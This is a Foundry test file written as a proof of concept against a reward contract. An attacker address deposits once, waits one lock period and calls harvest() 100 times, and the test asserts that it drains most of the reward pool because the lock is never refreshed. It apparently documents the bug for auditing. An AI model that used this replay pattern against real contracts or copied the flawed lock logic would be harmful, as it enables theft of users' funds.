// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/Protocol.sol";

contract MockToken is IERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    function mint(address to, uint256 amt) external { balanceOf[to] += amt; }
    function approve(address s, uint256 amt) external returns (bool) { allowance[msg.sender][s] = amt; return true; }
    function transfer(address to, uint256 amt) external returns (bool) { balanceOf[msg.sender] -= amt; balanceOf[to] += amt; return true; }
    function transferFrom(address f, address to, uint256 amt) external returns (bool) { allowance[f][msg.sender] -= amt; balanceOf[f] -= amt; balanceOf[to] += amt; return true; }
}

contract ResidualTest is Test {
    function test_repeatHarvestDrainsRewards() public {
        MockToken A = new MockToken();
        MockToken R = new MockToken();
        Protocol p = new Protocol(address(A), address(R));
        R.mint(address(p), 100e18);

        address attacker = address(0xA11CE);
        A.mint(attacker, 1e18);
        vm.startPrank(attacker);
        A.approve(address(p), 1e18);
        p.deposit(1e18);                     // deposit is fully withdrawable afterwards
        vm.warp(block.timestamp + 1 days + 1);   // clear the lock once
        for (uint256 i = 0; i < 100; i++) {
            p.harvest();                    // same lock is never refreshed
        }
        vm.stopPrank();

        emit log_named_uint("attacker reward", R.balanceOf(attacker));
        assertGt(R.balanceOf(attacker), 50e18, "harvest is replayable after one lock period");
    }
}
